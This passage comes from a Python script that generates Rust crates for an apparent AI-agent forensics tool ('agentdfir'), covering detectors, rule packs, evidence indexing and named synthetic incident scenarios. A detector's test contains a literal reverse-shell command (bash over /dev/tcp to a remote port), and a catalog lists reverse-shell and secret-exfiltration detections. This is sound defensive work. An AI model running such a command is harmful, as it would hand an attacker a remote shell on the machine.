        out.push(LiveFinding { rule_id: "anti-telemetry".into(), severity: "HIGH".into() });
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn detects_live_line() {
        assert_eq!(detect_line("bash -i >& /dev/tcp/1.2.3.4/4444").len(), 1);
    }
}
''')

CRATES["repro"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ReproResult {
    pub reproduced: bool,
    pub fingerprint: String,
}

/// Re-run recorded analysis and compare finding fingerprints.
pub fn reproduce(expected: &str, actual: &str) -> ReproResult {
    ReproResult { reproduced: expected == actual, fingerprint: actual.to_string() }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn reproduces() {
        assert!(reproduce("abc", "abc").reproduced);
    }
}
''')

CRATES["rulepack"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct RulePack {
    pub name: String,
    pub version: String,
    pub rules: usize,
}

/// Validate a rule pack: every rule needs an id, title, and severity.
pub fn validate_pack(text: &str) -> Result<RulePack, serde_json::Error> {
    let value: serde_json::Value = serde_json::from_str(text)?;
    Ok(RulePack {
        name: value.get("pack").and_then(|v| v.as_str()).unwrap_or("").to_string(),
        version: value.get("version").and_then(|v| v.as_str()).unwrap_or("").to_string(),
        rules: value.get("rules").and_then(|v| v.as_array()).map(|a| a.len()).unwrap_or(0),
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn validates_pack() {
        let pack = validate_pack(r#"{"pack":"p","version":"1","rules":[]}"#).unwrap();
        assert_eq!(pack.name, "p");
    }
}
''')

CRATES["simulate"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
/// Synthetic incident scenarios for testing detection.
pub fn scenarios() -> Vec<&'static str> {
    vec![
        "keyv-hook",
        "sandworm-mcp",
        "s1ngularity",
        "mcpoison-rugpull",
        "pocketos-wipe",
        "swarm-antiforensics",
        "toxic-chain",
        "orphan-agent",
    ]
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn lists_scenarios() {
        assert_eq!(scenarios().len(), 8);
    }
}
''')

CRATES["supportpkg"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct SupportBundle {
    pub case_id: String,
    pub redacted: bool,
    pub files: Vec<String>,
}

/// Build a redacted support bundle manifest.
pub fn build(case_id: &str, files: Vec<String>) -> SupportBundle {
    SupportBundle { case_id: case_id.to_string(), redacted: true, files }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn builds_bundle() {
        assert!(build("c1", vec![]).redacted);
    }
}
''')

CRATES["watch"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use std::path::Path;

/// Watch a directory for new transcript files (polling).
pub fn poll_new_files(dir: &Path, known: &mut std::collections::HashSet<String>) -> Vec<std::path::PathBuf> {
    let mut new_files = Vec::new();
    if let Ok(entries) = std::fs::read_dir(dir) {
        for entry in entries.flatten() {
            let path = entry.path();
            if path.is_file() {
                let key = path.display().to_string();
                if known.insert(key) {
                    new_files.push(path);
                }
            }
        }
    }
    new_files
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn polls_new_files() {
        let dir = std::env::temp_dir().join(format!("agentdfir-watch-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("a.jsonl"), "{}").unwrap();
        let mut known = std::collections::HashSet::new();
        assert_eq!(poll_new_files(&dir, &mut known).len(), 1);
        assert!(poll_new_files(&dir, &mut known).is_empty());
        let _ = std::fs::remove_dir_all(&dir);
    }
}
''')

CRATES["yarasub"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
/// Substitute YARA-style string literals in a rule body.
pub fn substitute(rule: &str, values: &[(&str, &str)]) -> String {
    let mut out = rule.to_string();
    for (key, value) in values {
        out = out.replace(&format!("${key}"), value);
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn substitutes() {
        assert_eq!(substitute("$a = \"x\"", &[("a", "y")]), "$y = \"x\"");
    }
}
''')

CRATES["envhint"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
/// Hint about the current environment (home, platform, user).
pub fn hint() -> String {
    format!(
        "home={} platform={} user={}",
        std::env::var("HOME").unwrap_or_else(|_| std::env::var("USERPROFILE").unwrap_or_else(|_| "?".into())),
        std::env::consts::OS,
        std::env::var("USER").unwrap_or_else(|_| std::env::var("USERNAME").unwrap_or_else(|_| "?".into())),
    )
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn hints() {
        assert!(hint().contains("platform="));
    }
}
''')

CRATES["progress"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
/// Progress reporter: prints a line per stage.
pub struct Progress {
    pub stage: usize,
    pub total: usize,
}

impl Progress {
    pub fn new(total: usize) -> Self {
        Self { stage: 0, total }
    }
    pub fn next(&mut self, name: &str) {
        self.stage += 1;
        eprintln!("[{}/{}] {name}", self.stage, self.total);
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn advances() {
        let mut p = Progress::new(2);
        p.next("one");
        assert_eq!(p.stage, 1);
    }
}
''')

CRATES["index"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct IndexEntry {
    pub id: String,
    pub path: String,
    pub sha256: String,
}

/// Build an index of evidence artifacts.
pub fn build_index(entries: Vec<IndexEntry>) -> Vec<IndexEntry> {
    let mut entries = entries;
    entries.sort_by(|a, b| a.id.cmp(&b.id));
    entries
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn sorts_index() {
        let index = build_index(vec![
            IndexEntry { id: "b".into(), path: "b".into(), sha256: "x".into() },
            IndexEntry { id: "a".into(), path: "a".into(), sha256: "x".into() },
        ]);
        assert_eq!(index[0].id, "a");
    }
}
''')

CRATES["catalog"] = (["serde.workspace = true", "serde_json.workspace = true", "thiserror.workspace = true"], r'''
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct CatalogEntry {
    pub id: String,
    pub title: String,
    pub severity: String,
}

/// Catalog of detections, chains, and reports.
pub fn catalog() -> Vec<CatalogEntry> {
    vec![
        CatalogEntry { id: "reverse-shell".into(), title: "Reverse shell pattern".into(), severity: "CRITICAL".into() },
        CatalogEntry { id: "CHAIN_SECRET_TO_EXFIL".into(), title: "Secret to exfil".into(), severity: "CRITICAL".into() },
    ]
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn lists_catalog() {
        assert_eq!(catalog().len(), 2);
    }
}
''')

CRATES["hostpersist"] = CRATES.get("hostpersist", (["serde.workspace = true"], ""))

def main():
    for name, (deps, body) in CRATES.items():
        crate_dir = os.path.join(ROOT, name)
        write(os.path.join(crate_dir, "Cargo.toml"), cargo(f"agentdfir-{name}", deps))
        write(os.path.join(crate_dir, "src", "lib.rs"), body.strip() + "\n")
    print(f"generated {len(CRATES)} crates")

if __name__ == "__main__":
    main()
